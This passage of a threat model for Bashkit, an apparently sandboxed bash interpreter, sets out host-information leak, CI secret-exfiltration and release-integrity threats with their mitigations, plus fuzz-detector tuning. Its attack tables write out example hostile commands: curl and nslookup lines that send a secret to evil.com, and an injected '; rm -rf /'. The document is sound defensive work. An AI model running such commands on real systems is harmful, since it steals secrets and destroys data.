| TM-INF-024 | Host env side-channel via clap `Arg::env(...)` | uutils-ported clap builtins (currently `ls`: `.env("TABSIZE")`/`.env("TIME_STYLE")`) resolved defaults from `std::env`, not `ctx.env`, (1) presence-probe of host env vars via `ls` behaviour; (2) a host-set `TIME_STYLE` became a value source for an unimplemented option, tripping the unsupported-option gate on every plain `ls` for unrelated tenants | Four-layer fix: (1) codegen, `bashkit-coreutils-port` strips runtime `.env(...)` calls and emits a sidecar `<UTIL>_ENV_DEFAULTS: &[EnvDefault]` table per stripped annotation; (2) virtual-env shim, `crate::builtins::clap_env::apply_env_defaults` rewrites argv from `ctx.env` (never `std::env`) before `try_get_matches_from`, emulating clap's "argv > env > default" precedence; (3) static guards, `no_clap_env_in_generated_parsers` forbids runtime `.env(` in `generated/*.rs`; `every_generated_parser_emits_env_defaults_table` enforces the sidecar on every util; `no_host_env_reads_in_generated_code` recursively forbids `std::env::var*` reads in `generated/**`, covering vendored uucore module bodies (which have no `ctx` and so cannot reach the virtual env) — `bashkit-coreutils-port`'s `fold_host_env` folds names allow-listed in `vendored.toml`'s `host_env` to "unset" at port time and aborts the port on any other env read, so upstream adding one (as it did with a `POSIXLY_CORRECT` probe in `format/argument.rs`) fails drift loudly; (4) defence-in-depth, workspace `clap` drops the `env` cargo feature, so a re-introduced `.env(...)` fails to compile. Coverage: `ls_ignores_host_time_style_and_tabsize` (host env ignored) and `ls_honors_virtual_env_time_style` (virtual env honoured) | **FIXED** |
| TM-INF-025 | Untrusted generated Rust runs in drift sync with repository write token | The coreutils drift sync regenerates Rust from third-party `uutils/coreutils` `uu_app()` then builds/tests bashkit; if the generator preserved arbitrary upstream statements and the job held `contents: write`/`pull-requests: write`, malicious upstream code could execute with repository write impact | Two-layer fix: (1) `bashkit-coreutils-port` validates args-mode `uu_app()` before emission, accepts only a single tail clap `Command` builder chain, or `let <ident> = Command::new(...)<chain>; <ident>.<method>(...)<chain>` with the tail chained off the let-bound ident; both shapes pass a disallowed-method/closure/macro/block visitor. Regression tests `rejects_executable_statements_in_uu_app`, `rejects_let_with_non_command_initializer`, `rejects_tail_not_chained_off_let_binding`, `rejects_three_statement_body`. (2) Since 2026-12 the weekly `.github/workflows/coreutils-drift.yml` only detects drift: its single job holds no secrets, no `id-token`, and only `contents: read`, and fails instead of opening a PR (pinned by `uutils_workflows_hold_no_secrets`). Maintainers run `just sync-coreutils` (`scripts/sync-coreutils.sh`) in a sandbox that holds no credentials, review the generated-only diff, and commit it themselves | **FIXED** |
| TM-INF-026 | Fork-PR secret exfiltration via approved CI run | GitHub's first-time-contributor gate runs the workflow **from the PR head**, and approved contributors auto-run thereafter. Earlier CI jobs exposed a broad `DOPPLER_TOKEN` at job level, so a fork PR editing `examples/*.rs`/`build.rs`/scripts could exfiltrate every secret in the Doppler config | Trusted-run gates (`github.event_name == 'push'` / release tags) exclude PR execution from secret-backed examples. `.github/workflows/{ci,js,publish-js}.yml` pass only a single capped `OPENROUTER_API_KEY` secret to the step env of optional LLM example runs (Docker inherits by name, without putting its value in argv), and release-only secrets (such as `homebrew-tap`) live in tag-restricted GitHub Environments. `scripts/tests/test_maintenance_security.py` verifies push-only gating and secret scoping. CI has contents-read permission only and checkout credentials are not persisted anywhere they could reach untrusted code (TM-INF-034). Release examples install the committed dependency lockfile with lifecycle scripts disabled before linking the built artifact; `scripts/tests/test_ci_supply_chain.py` enforces both boundaries | **FIXED** |
| TM-INF-027 | Package publish from unverified release refs | A user with Actions/write privileges could dispatch release/publish workflows from a branch or unprotected `vX.Y.Z` tag; `release.yml` dispatches downstream workflows with `--ref "$TAG"`, and `publish-js.yml` treated stable `package.json` semver as `latest` even on non-tag refs, an attacker-controlled ref could source official crates.io/npm/PyPI/CLI/Homebrew artifacts | Release dispatches require full ref `refs/heads/main`; `release.yml` verifies the source is reachable from `origin/main` and the created tag resolves to the current `GITHUB_SHA` before dispatching; `publish.yml` rejects manual runs unless `GITHUB_REF` is a stable release tag matching `Cargo.toml` on a main-reachable commit; `publish-js.yml` requires main-reachable commit, assigns npm `latest` only for stable `vX.Y.Z` tag refs matching `package.json`; `publish-python.yml` applies the same main-reachable stable-tag + Cargo version gates; `cli-binaries.yml` accepts only stable `vX.Y.Z` inputs and verifies workflow ref = tag = `Cargo.toml` version on a main-reachable commit before building/uploading or updating Homebrew; CLI and C ABI validation resolve the fetched tag to an immutable commit, read its checked-out manifest, and export that SHA to all build jobs, preventing tag movement from substituting unvalidated source. Real Git tag-movement regressions: `scripts/tests/test_release_security.py`. Crates.io upload jobs obtain masked short-lived OIDC tokens after credential-free verification and revoke them at job completion; registry trust binds the repository, `publish.yml` and `release` environment. That environment must allow only main and release tags; its policy and per-crate trust require external configuration | **FIXED** |
| TM-INF-028 | JS callback errors expose host stack traces | When a caller-supplied output, custom-builtin or embedded-runtime host callback throws, propagating `error.stack` or an unsanitized message can expose host file paths and internal function names across the sandbox boundary | Native and wasm bindings propagate `error.message` only, strip absolute-path and `file://` segments, and cap diagnostics at 256 characters. Regressions: `onOutput error does not leak stack trace or host paths` in `crates/bashkit-js/__test__/streaming-output.spec.ts` and `callback errors do not leak host paths or stacks` in `crates/bashkit-wasm/__test__/bashkit-wasm.test.mjs`; mitigations annotated `THREAT[TM-INF-028]` in the binding implementations; embedded-runtime host callbacks also reject unsupported/deep JSON values and same-instance reentry | **FIXED** |
| TM-INF-030 | Raw callback or custom-builtin errors leak host internals through ScriptedTool/ToolImpl/ToolRegistry | Tool callbacks and operator-provided ScriptedTool builtins may return errors containing API keys, connection strings, or stack traces; output is attacker-influenced and agent-visible | `sanitize_errors` defaults to true on `ScriptedTool`, `ToolImpl`, and the cross-runtime `ToolRegistry`; ScriptedTool wraps custom builtins so fatal errors use the same generic message while cancellation/resource-limit errors remain actionable; every shell/Python/TypeScript registry surface applies the boundary (`bashkit-scripted-tool`: `scripted_tool/execute.rs`, `scripted_tool/mod.rs`, `tool_def.rs`, `tool_registry.rs`) | **MITIGATED** |
| TM-INF-031 | `final_env` capture bypasses output filtering and size caps | When `capture_final_env` is enabled, env contents are a user-visible output channel that could leak internal markers or exceed output limits | Visibility filtering + output-byte cap applied when building `final_env` (`interpreter/mod.rs`) | **MITIGATED** |
| TM-INF-032 | Competitor fixture import executes untrusted upstream code in CI | Automatically downloading or mechanically copying third-party regression scripts into a host-shell oracle would let a compromised upstream run arbitrary commands with CI permissions; a source commit hash proves provenance, not trust | Competitor corpora are manually reviewed, data-only JSON checked into the repository with full commit provenance; CI performs no fetch; Bashkit cases run in the VFS with normal resource limits; only cases explicitly marked `real_bash` run under the host oracle, with a cleared environment and temporary cwd. The schema/classification gate is `competitor_corpus_has_complete_provenance_and_classification`; process contract is [Testing Strategy](../operations/testing.md) | **MITIGATED** |
| TM-INF-033 | `time` becomes a high-resolution host timing oracle or exposes host-process metrics | Untrusted scripts repeatedly measure small operations or request GNU CPU/RSS fields to infer co-tenant and host behavior | Monotonic elapsed time follows Bashkit's portable/virtual clock; the Hardened profile floors elapsed values into 100 ms buckets; CPU, RSS, and other host-process fields deterministically report `unavailable`; verbose output includes only Bashkit-owned counters | **MITIGATED** |
| TM-INF-034 | Checkout token readable by untrusted CI code outside `ci.yml` | `actions/checkout` writes the job's `GITHUB_TOKEN` into `.git/config` as `http.<host>.extraheader` unless `persist-credentials: false` is set. Only `ci.yml` set it, so the pull-request-triggered `js.yml`, `python.yml`, `coverage.yml` and `site.yml` handed a live repository credential to fork-authored code (dependency `build.rs`, npm lifecycle scripts, pytest, `pnpm build`) running in the same job, and the release-time build/test jobs of `publish-js.yml`, `publish-python.yml` and `publish-wasm.yml` did the same for artifact builds. `release.yml` additionally inherited the repository default permissions rather than declaring its own | Every checkout that does not back an authenticated `git`/`gh` call now sets `persist-credentials: false`; the credential survives only in the eight tag-verification, source-verification and release jobs that push or fetch with it, all of which run from `main`-reachable refs and execute no PR-authored code. `release.yml` declares a top-level `permissions: contents: read` so the job's `contents`/`actions` write scopes stay opt-in. The rule is derived, not allowlisted: `scripts/tests/test_ci_supply_chain.py` fails any job that persists the token without running `git`/`gh`, and any job at all in a pull-request-triggered workflow that persists it | **FIXED** |
| TM-INF-036 | Lazy filesystem callback errors leak host details | A `FileSystem.lazy()` callback throws with a stack or host path, and the message reaches script stderr | The TS dispatcher sends only `error.message`, strips path-like and IPv4 segments and caps it at 256 chars (same rules as TM-INF-028); native TSFN failures surface as a generic `lazy filesystem callback failed`. Rust `LazyProvider` errors reach stderr unchanged; the trait documentation requires providers to keep host details out of them. Hostnames, IPv6 and credentials in messages pass through, so the embedder must keep secrets out of error text. An error with a known errno `code` shows only the fixed text of that errno; `FileSystem.host()` in Node uses the same dispatcher code. Python `FileSystem.host()` never shows the text of an exception: an `OSError` gives the fixed text of its errno, and of any other exception the script sees the class name, while the host gets it through `sys.unraisablehook`. Regressions: `lazy: callback errors are sanitized`, `test_errors_never_show_the_text_of_the_exception` | **MITIGATED** (embedder keeps secrets out of messages) |
| TM-INF-037 | Unclaimed add-on name on PyPI | A published `bashkit` has the extra `llm = ["bashkit-llm"]` before that project exists; a stranger creates it, and `pip install "bashkit[llm]"` runs their code | `publish-python.yml` uploads bashkit only when PyPI has every package that an extra names in the same version. A name that a stranger took first makes `publish-add-ons.yml` fail, and a person looks at it ([Release Process](../operations/release-process.md#add-on-packages)). npm names are in our scope. Test: `test_release_workflow.py` | **MITIGATED** |
| TM-INF-038 | Poisoned build cache in a release | The Actions cache of `main` is readable at every release tag. Code that runs once in any job on `main`, such as a compromised build dependency, stores a changed pnpm store or cargo `target/`; the release restores it and publishes the result with valid provenance | No release workflow reads or writes the Actions cache: no `actions/cache` or `rust-cache`, no `cache:` of a setup action, the default caches of `setup-uv` and `setup-node` switched off, and `add-ons.yml` skips its cache when `publish-add-ons.yml` calls it. Dependencies come from the registries and are checked against the lockfiles. `test_release_security.py` checks every workflow that can publish, and fails for a new one that is not on its list. Residual: a compromised dependency that the lockfile itself names | **FIXED** |

**Release compiler credentials**: `publish.yml` verifies each crate using
`cargo publish --dry-run` without registry credentials, then runs a separate
`cargo publish --no-verify` upload with the step-scoped registry token. Dependency
build scripts and proc macros therefore do not inherit the publish token during
verification. This separates process environments; it does not isolate later
steps from a compromised compiler dependency persisting on the same runner.
Workflow execution regressions inspect verification/upload environments in
`scripts/tests/test_release_security.py`.

**TM-INF-035 — Windows signing authority**: Compiler dependencies and native
modules must not inherit the production code-signing identity. Windows builds
upload unsigned artifacts in a namespace the PyPI publisher never downloads.
Only a separate, source-validated release job receives Azure OIDC signing
access; it compiles no code and never imports the wheel. Its federated identity
is bound to `release-windows-signing`, whose deployment policy must restrict
release tags, and its signer role is scoped to the validated Public Trust
profile. Python/metadata files and the file set must survive signing unchanged;
every native signature and timestamp is checked again after packing. Missing
credentials, signatures, timestamps or repaired RECORD hashes block publishing.
External environment/profile provisioning must complete before this release
gate is merged. Regression coverage: `scripts/tests/test_windows_signing.py`.

**TM-INF-022**: Generalizes TM-INF-016 to the whole builtin surface. Originating bug:
`builtins/jq/` formatted jaq compile/parse errors with `{:?}`, leaking the jaq `File`
struct, the prepended compat-defs source, and raw `Undefined::Filter(N)` tags. Fixed via
`format_compile_errors` / `format_load_errors` (short jq-style messages, ≤ 1 KB),
then generalized via the static + dynamic + fuzz guards in the table. New builtins wrapping
library errors must use Display (`{}`) or a domain formatter, reference shape:
`format_compile_errors` in `builtins/jq/errors.rs`.

The 1 KB ceiling also binds diagnostics the *interpreter* writes, not just
builtins wrapping libraries. Arithmetic errors named the whole expression and
the whole unparsed rest (the "error token"), both straight from the script, so
one expression under `MAX_ARITHMETIC_EXPANSION_BYTES` rendered a diagnostic
about twice its size -- `arithmetic_fuzz` (nightly fuzz run 270) tripped
`assert_no_leak` with 1,076 bytes from a 507-byte expression. Each echoed
fragment is now bounded by `MAX_ARITHMETIC_DIAG_ECHO` via
`interpreter::arithmetic::diag_echo`, which keeps the fixed explanatory text
that follows it (L-ARITH-002). Any new diagnostic that quotes script text back
has the same obligation: bound the quoted run, not the finished line.

The flip side is a false positive. A diagnostic that quotes script text back
can quote a banned shape the *input* supplied, which is not a leak: real bash
echoes the same text, and the named internal (the arithmetic tokenizer's `Tok`
enum, say) is never formatted. Two independent defenses handle this, and a
fuzz target that inlines raw bytes needs one of them: either its diagnostic
matches a template `strip_real_shell_error_lines` recognizes, or the target
pre-filters with `input_echo_would_trip` as `glob_fuzz`, `cpython_fuzz`, `python_fuzz`, `ts_fuzz` and
`arithmetic_fuzz` do. Arithmetic diagnostics are not one of those templates,
so `arithmetic_fuzz` went red in run 271 on `:A>>=::TTA:::Tok::::` until it
pre-filtered. Adding a builtin whose errors quote user text means choosing one
of the two, never relaxing `UNIVERSAL_BANNED`.

A pre-filter that matches the raw input is not enough, because the banned shape
need not be in the input at all -- the diagnostic's own punctuation can finish
it. Arithmetic errors render `{diag_echo(expr.trim())}: {msg}`, so run 295's
`wZTok:` picked up the message separator's colon and the line read `bash: line
1: wZTok:: syntax error in expression (error token is ":")`, spelling `Tok::`
across the join while the script contained only `Tok:`. `input_echo_would_trip`
therefore renders the slot with the punctuation a diagnostic places around it
(`DIAGNOSTIC_ECHO_PAD`) before matching, and matches the trimmed text because
the slot holds `expr.trim()`. The same join completes the space-prefixed
` { code:` shape from the `bash: line N: ` prefix. Keeping this in the gate
rather than widening `strip_real_shell_error_lines` to the arithmetic template
is deliberate: that template's `{msg}` half is bashkit's own text, the one slot
where a genuine Debug leak would appear, so stripping the line would blind the
detector exactly where it has to look. A skipped input hides nothing, because
the skip condition is that the shape is attributable to the input.

Run 272 showed the same false-positive class reaches the **host canary**, and
that the detector itself is what arms it. `assert_fuzz_invariants` compares
output against `FUZZ_HOST_CANARY` with `contains`, and that comparison is
instrumented: libFuzzer recovered the needle as a 32-byte `PersAutoDict` entry
(`DE: "BASHKIT_FUZZ_HOST_CANARY_47a83bc"`), crossed the remaining bytes in from
the corpus, and fed `arithmetic_fuzz` an expression carrying the whole canary
(`**HOST_CARY:ARY_47a83bcf_DO_NOT_LHi&<canary>EAKa`). The diagnostic echoed it
and the canary assertion fired with no builtin having touched host env.
Obfuscating the constant does not help — the reconstructed needle is still
compared — so the canary check is now **attribution-based**: a canary
occurrence is a TM-INF-013 leak only when the executed script cannot account
for it. `assert_fuzz_invariants` therefore takes the script, and
`input_echo_would_trip` counts the canary alongside `UNIVERSAL_BANNED` so
pre-filtering targets skip these inputs before executing them. Both layers are
kept: the pre-filter saves the execution, the attribution check covers every
target that inlines input, including those with no pre-filter. A canary in
output that the script does not contain still fails, unchanged.

Run 304 showed the opt-in half of that design does not hold, and the banned
shapes now follow the canary's rule. The pre-filter was reaching only 6 of 25
targets, so five went red in one night on shapes libFuzzer had harvested from
the detector's own `contains`: `envsubst_fuzz` and `archive_fuzz` on
`Undefined::`, `csv_fuzz` and `tomlq_fuzz` on `/.rustup/toolchains/`, and
`printf_fuzz` on `builtin failed unexpectedly`. None of the echoes came from a
template `strip_real_shell_error_lines` knows -- they were *builtin*
diagnostics quoting their operand (`tomlq: path '<input>' not found`) or, for
`archive_fuzz`, a `gzip | gunzip` roundtrip handing the input straight back --
so neither existing defense applied, and enumerating every builtin's format
string does not scale. `assert_fuzz_invariants` now skips a banned shape the
executed script itself spells (`script_explains`, NUL-stripped and padded with
`DIAGNOSTIC_ECHO_PAD` like the input gate), exactly as it already skips an
attributable canary. The harness applies this to every caller, so a new target
cannot forget it; the stderr byte cap stays absolute, because attribution
excuses an echoed shape and never a flood. The per-target pre-filters stay for
the case attribution cannot see: a shape spelled where the quoted slot meets
script text *inside* the script, as in run 295.

The excuse is whole-script and whole-stderr, which does hide a genuine leak of
a shape the same execution also echoes. Narrowing it to occurrences sitting
next to quoted script text was rejected on evidence: a diagnostic frames its
slot with its own punctuation, so the neighbouring bytes are template text.
`printf '%d' 'Undefined::'`, the minimized form of one of the five run-304
failures, renders `bash: line 1: printf: Undefined::: invalid number` -- the
shape is framed by `printf: ` and `: invalid number`, while the script frames
it with `'`, so an adjacency rule finds no common run beyond the shape and
calls it a leak. The run-304 units pass such a test only because their
neighbouring bytes happened to come from the input, and libFuzzer minimizes
toward the bare shape. The residual miss is per-input, not per-bug: carrying
the shape is a feature of the input rather than a precondition of the leak, so
the same formatter is reached through inputs that do not carry it, and the
static source scan and the per-tool `assert_no_leak` cases stay absolute. Only
a formatter whose leak is *triggered* by parsing the shape is genuinely
hidden.

Run 45932089002 turned both halves of that design red again, each for a
reason the earlier runs had not reached, and neither was a product bug.

`csv_fuzz` reported the host canary in stdout from the input
`BASHKIT_FUZZ_HOST_CANARY_47a83bcf_D"O_NOT_LEAK`. `echo` passed the bytes
through verbatim and `csv headers` then removed the `"` as its CSV quote
character, printing the canary whole — so the output carried a token the script
text never spelled, and attribution could not account for it. This is the
run-272 forgery one parser further down the pipeline: libFuzzer still harvests
the canary from the detector's own `contains`, and a spliced quote now survives
the comparison that a spliced NUL already did not. `carries_through_expansion`
therefore strips `DROPPED_BY_PARSERS` as well as NUL. Stripping can only add
matches, and no banned shape and no part of the canary contains any of those
characters, so the matches it adds are a parser dropping punctuation out of
script text.

That is an over-approximation, deliberately. The strip is unconditional and
context-free, while a real parser drops those characters only in particular
positions — a `"` inside single quotes is data the shell keeps, `\` goes only
in escape position, and the csv quote rules are not the shell's — so a match
can be added for a splice no parser would have undone. Combined with
attribution being whole-script and whole-stderr, a fragment spliced in one part
of the script can excuse a genuine occurrence elsewhere in the same execution.
This is the same residual false negative `script_explains` carries, accepted
for the same reasons, and erring toward over-approximation is the right
direction here: under-approximating is what turns the nightly red on the
detector's own dictionary, as runs 272, 304, 310 and 45932089002 each did.

`printf_fuzz` tripped the stderr byte cap with 1,283 bytes. `printf '%d %o %x'`
cycles its format over every operand, so 34 non-numeric operands drew 34
`invalid number` diagnostics: output linear in the input, bounded, and well
inside the `max_stderr_bytes(4096)` the target itself configures. The harness
was holding a whole-execution budget to a single diagnostic's size, so any
script landing in 1024..=4096 was guaranteed to fail — the cap was
unsatisfiable rather than strict. The fuzz path now has its own
`MAX_FUZZ_STDERR_BYTES` at the largest configured ceiling, which preserves what
the assertion was written for: it says the engine honored the stderr limit it
was given, and 10 MB of library spam still fails.

The first attempt raised the one shared `MAX_STDERR_BYTES` instead, which also
moved `assert_no_leak` — the strict path the threat model calls absolute — from
1 KiB to 4 KiB, letting a builtin emit kilobytes of Debug spam past it. Review
caught it; the caps are now separate constants and
`loosening_the_fuzz_cap_did_not_loosen_the_strict_path` fails if they are ever
collapsed back. Attribution still cannot relax either
(`attribution_does_not_relax_the_stderr_cap`, now sized off the constant so
raising a cap cannot quietly turn it into a no-op). Eight targets configure no
limit at all and so take the 1 MiB default; for them the harness cap is the
operative bound rather than a satisfiable one, so the same false positive can
recur there, and the fix then is to give that target an explicit
`max_stderr_bytes`. Crash-unit replays for both failures live in
`crates/bashkit/tests/fuzz_crash_regressions.rs`.

Display of a **Bashkit** error is not a safe formatter either: `Error`'s own
variants stringify as Rust enum shapes (`io error: `, `internal error: `) that
no shell prints, and `internal error:` is in `UNIVERSAL_BANNED`. Builtins
reporting a filesystem failure must render the reason with
`crate::error::io_error_reason`, which maps the `io::ErrorKind` to the
`strerror` text real tools print (`No such file or directory`) while keeping a
custom `FileSystem` backend's own richer wording (`filesystem is read-only`)
verbatim. Redirection diagnostics share the same helper.

Most file-reading builtins go through `builtins::read_text_file` /
`read_stream_file`, so a single leaking formatter there reached ~25 tools at
once (`wc`, `sort`, `cut`, `nl`, `awk`, `paste`, `uniq`, `rev`, `tac`,
`column`, `jq`, `diff`, …); `cat`, `head`, `tail` and `strings` read the VFS
directly and leaked it separately, as did `rg`, `sed` and `json`. The sweep
is complete: `builtin_fs_error_tests` walks all thirty file-reading builtins
and fails on any banned shape in either stream.

A diagnostic also has to reach the right stream. `grep` accumulated its
`grep: FILE: ...` line into the stdout buffer, so `grep foo *.log | wc -l`
counted it as a match — a wrong-stream bug is a data-corruption bug, not a
cosmetic one. Status matters too: GNU `grep`, `sed` and `rg` report an
unreadable operand as exit 2, which outranks both "matched" and "no match".

A related shape: a user-reachable failure classified as `Error::Internal`
aborts the whole script *and* prints `internal error:`. Nightly `glob_fuzz`
run 228 caught `od`/`xxd`/`hexdump` doing this for a missing operand, where
real `od` exits 1 and lets the script continue. An unreadable operand is
ordinary command failure, so it belongs in `ExecResult`, not in `Error`.

The fuzz layer also catches three sister threats with the same
machinery (`bashkit::testing::assert_fuzz_invariants`):
- **TM-INF-013 regression**: `fuzz_init()` seeds the host OS env with
  the magic value `BASHKIT_FUZZ_HOST_CANARY_47a83bcf_DO_NOT_LEAK` once
  per process. Every fuzz iteration asserts the canary appears in
  neither stdout nor stderr, a builtin reading `std::env::vars()`
  instead of the sandboxed `ctx.env` trips this immediately. The
  assertion is scoped by attribution: a canary the executed script
  itself contains is the shell echoing input back, not a host read
  (run 272, above), so only an unexplained occurrence fails.
  Attribution looks through the characters a parser on the way *deletes*
  from the data it carries (`DROPPED_BY_PARSERS`: NUL from shell word
  expansion, and `"`/`'`/`\` from shell quote removal or the `csv`
  field parser), because a canary spliced with one of those still
  arrives intact (run 45932089002, below).
- **TM-INF-016 (host paths)**: `UNIVERSAL_BANNED` includes `/rustc/`,
  `/.cargo/registry/`, `target/{debug,release}/deps/`,
  `/.rustup/toolchains/` so leaked panic backtraces / build-artifact
  paths fail the assertion.
- **stderr flooding**: one bad input that produces 10 MB of
  library-error spam trips this. There are **two** caps, and they are
  deliberately different. The strict per-builtin path
  (`assert_no_leak`) stays at `MAX_STDERR_BYTES` (1 KiB): a
  hand-written `no_leak_*` case controls its own input and has no
  reason to emit kilobytes. The fuzz path (`assert_fuzz_invariants`)
  uses `MAX_FUZZ_STDERR_BYTES` (4 KiB), the largest `max_stderr_bytes`
  any target configures, because a target inlines bytes it did not
  choose and the engine truncates only at the limit that target
  declared — so a tighter harness number there is unsatisfiable rather
  than strict (run 45932089002, below). Keeping them separate matters:
  sharing one constant is how raising the fuzz figure first silently
  relaxed the strict path. The bound on a *single* diagnostic is a
  third, separate invariant (L-ARITH-002,
  `MAX_ARITHMETIC_DIAG_ECHO`), also 1 KiB.

Fuzz/proptest targets inline arbitrary input bytes into shell scripts, so bash/ls/uutils
clap CLIs echo the input verbatim in error chrome (`bash: <cmd>: command not found`,
`error: unexpected argument '<input>' found`, usage/tip lines, …). Those echoes can
accidentally form a banned substring, e.g. input `Tok"` renders as
`bash: Tok:: command not found`, matching the parser-token shape `Tok::`; or input
containing `/rustc/` lands in clap's quoted-argument chrome and trips the host-path
check. These are not internal Debug leaks. To keep the detector strict on real internals
while suppressing this false-positive class, `assert_fuzz_invariants` strips lines
matching a recognized real-shell or clap error template before the banned-shape check;
the byte-length cap runs on the unfiltered stderr and the host-canary check runs on
whatever the script cannot account for, so flood
and TM-INF-013 regressions are still caught. The strict per-builtin path
(`assert_no_leak`) is unchanged, non-fuzz tests must not produce shell echoes at all.

The recognized-template list is the whole mechanism, so **any diagnostic that
echoes a user-supplied path must use a real shell template**. Nightly `glob_fuzz`
run 218 failed on input `</r\0ustc/`: the shell drops the NUL during expansion, so
the redirect target became `/rustc/` *after* the target's own input pre-filter had
run, and bashkit's redirection diagnostic rendered the Rust error-enum `Display`
(`bash: /rustc/: io error: file not found`) — an unrecognized template, reported as
a TM-INF-016 host-path leak. Fixed at the source by
`interpreter::redirection::redirect_error_reason`, which drops the `io error: `
enum prefix and replaces *errno-restating* messages with the `strerror` text real
bash prints (`No such file or directory`, `Permission denied`, `Is a directory`, …).

Deliberately narrow: only messages that add nothing to their `io::ErrorKind` are
replaced — the VFS placeholders in `ERRNO_RESTATING_MESSAGES`, plus errors carrying
a `raw_os_error` (whose `Display` appends a non-bash `(os error N)` suffix). Every
other message survives verbatim, because a backend-specific reason tells an agent
*why* in a way the bare errno cannot: `filesystem is read-only` must not collapse
into `Permission denied`, and a custom `FileSystem` impl's own wording is the only
diagnostic its embedder gets. Those specific reasons are instead covered by adding
their fixed templates to the echo filter.

Run 219 (`\n \0{ code:<(])\n`) exposed the mechanism behind both failures and a
second, independent gap:

- **The pre-filter checked the raw bytes, but the shell transforms them.** NUL is
  dropped during word expansion, so `\0{ code:` and `</r\0ustc/` slip past a
  literal `contains` and reappear in stderr as ` { code:` and `/rustc/`. Targets
  now call `testing::input_echo_would_trip`, which checks the input as the shell
  will render it back. Quote and backslash removal can synthesize shapes the same
  way, which is why the detector must not depend on the pre-filter alone.
- **The echo filter was line-based, but the input slot can contain newlines.** A
  command name ending in `\n` renders bash's one-line `command not found`
  template across two lines, and neither half matched. Matching is now span-based:
  an unclosed `bash: `/`ls: cannot access ` line extends to the *first* later line
  ending in a template suffix. Closing on the earliest candidate keeps the span
  minimal so a leak printed after a complete diagnostic still survives, and a leak
  cannot be swallowed *inside* a span because each shell diagnostic is formatted
  and written as one string with nothing interleaved.

Run 229 (`\n$r\n~\n-Tok:\n~:`) showed the assumption underneath the span rule was
only half true. The filter matches one diagnostic per line, which requires each
diagnostic to *end* its line — but the command-resolution diagnostics were built
with `format!("bash: {}: command not found", name)` and friends and never
terminated, so three consecutive failures arrived as one run-on line:

    bash: /home/sandbox: Is a directorybash: -Tok:: command not foundbash: ~:: command not found. Did you mean: :?

That line opened with a recognized template but ended with a suggestion suffix, so
nothing was stripped and the echoed `-Tok:` — rendered `-Tok::` by the template's
own `: ` separator — tripped the parser-token shape `Tok::`. The pre-filter could
not have caught it either: the input holds a single colon, and the second one comes
from the template.

Fixed at the source rather than in the filter. **Every `bash:` diagnostic written to
stderr terminates its own line**, which is what real bash does (`bash -c $'~\n-Tok:'`
prints two `$`-terminated lines under `cat -A`). The run-on was a user-visible defect
in its own right: a host that splits stderr into lines saw two failures as one. The
newline is added at the emit sites in `interpreter/mod.rs` (`command_not_found_message`
and the `try_execute_script_by_path` stat/dir/permission diagnostics) and at the
process-substitution refusal in `interpreter/redirection.rs`, whose sibling return in
the same function already terminated. `Error::Execution` payloads are deliberately
left unterminated: they surface through a `Display` impl, not through stderr.

Regression coverage: `tests/integration/glob_fuzz_scaffold_tests.rs` replays all three
crash inputs through all three scripts the target builds, pins the terminator on each
command-resolution diagnostic, and asserts two consecutive failures land on separate
lines; the `strip_*`/`input_echo_would_trip` unit tests in `src/testing.rs` pin both
the strip and keep directions.

**TM-INF-013**: The jq builtin previously called `std::env::set_var()` to expose
shell variables to jaq's `env` function. This also made host process env vars (API keys, tokens)
visible. Additionally, `set_var` is thread-unsafe (unsound in Rust 2024 edition). Fixed: a custom
`env` def in `builtins/jq/compat.rs` reads from a `$__bashkit_env__` global wired up in
`builtins/jq/mod.rs` from `ctx.env`/`ctx.variables`.

**TM-INF-014**: `$$` previously returned `std::process::id()` (real host PID); now returns
virtual PID, see table.

**TM-INF-015**: see table, allowlist "blocked" errors previously echoed `user:pass@` URLs.

**TM-INF-016**: multiple error paths leaked internals, `error.rs` wrapped `std::io::Error`
(host paths), `network/client.rs` wrapped reqwest errors (resolved IPs, TLS info),
`git/client.rs` included VFS paths/remote URLs, `scripted_tool/execute.rs` used `{:?}` while
`BashTool` used `error_kind()`. Fixed: consistent Display format; external errors wrapped with
sanitized messages (`sanitize_error_message()`, `Error::network_sanitized()`).

**Current Risk**: MEDIUM - Caller must sanitize environment variables; jq leaks host env

**Caller Responsibility** (TM-INF-001): Do NOT pass sensitive env vars:
```rust
// UNSAFE - leaks secrets
Bash::builder()
    .env("DATABASE_URL", "postgres://user:pass@host/db")
    .build();

// SAFE - only pass needed vars
Bash::builder()
    .env("HOME", "/home/user")
    .build();
```

#### 3.2 Host Information

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INF-005 | Hostname | `hostname`, `$HOSTNAME` | Returns configurable virtual value | **MITIGATED** |
| TM-INF-006 | Username | `whoami`, `$USER` | Returns configurable virtual value | **MITIGATED** |
| TM-INF-007 | IP address | `ip addr`, `ifconfig` | Not implemented | **MITIGATED** |
| TM-INF-008 | System info | `uname -a`, `nproc` | Returns configurable virtual values; `nproc` reports the constant `VIRTUAL_NPROC` (4), never the host core count | **MITIGATED** |
| TM-INF-009 | User ID | `id` | Returns hardcoded uid=1000 | **MITIGATED** |

**Current Risk**: NONE. Implementation: `builtins/system.rs`, `hostname` (default
"bashkit-sandbox"), `uname` (hardcoded Linux 5.15.0), `whoami` (default "sandbox"),
`id` (uid/gid 1000), all configurable via `Bash::builder().username(..).hostname(..)`.
Shell identity variables are synthetic constants, never host values:
`PATH=/usr/local/bin:/usr/bin:/bin` (`DEFAULT_PATH`), `SHELL=/bin/bash`,
`SHLVL=1`, `OSTYPE=linux-gnu`, `HOSTTYPE=x86_64`,
`MACHTYPE=x86_64-pc-linux-gnu`, `PPID=0`. Builder `env(..)` overrides them.
Covered by `threat_env_vars_explicit_only`.

#### 3.3 Network Exfiltration

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INF-010 | HTTP exfil | `curl https://evil.com?data=$SECRET` | Network allowlist | **MITIGATED** |
| TM-INF-011 | DNS exfil | `nslookup $SECRET.evil.com` | No DNS commands | **MITIGATED** |
| TM-INF-012 | Timing channel | Response time variations | Not addressed | Minimal risk |

**Current Risk**: LOW - Network allowlist blocks unauthorized destinations

---

### 4. Injection Attacks

#### 4.1 Command Injection

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INJ-001 | Variable injection | `$user_input` containing `; rm -rf /` | Variables not re-parsed | **MITIGATED** |
| TM-INJ-002 | Backtick injection | `` `$malicious` `` | Parsed as command sub | **MITIGATED** |
| TM-INJ-003 | eval bypass | `eval $user_input` | eval sandboxed (builtins only) | **MITIGATED** |
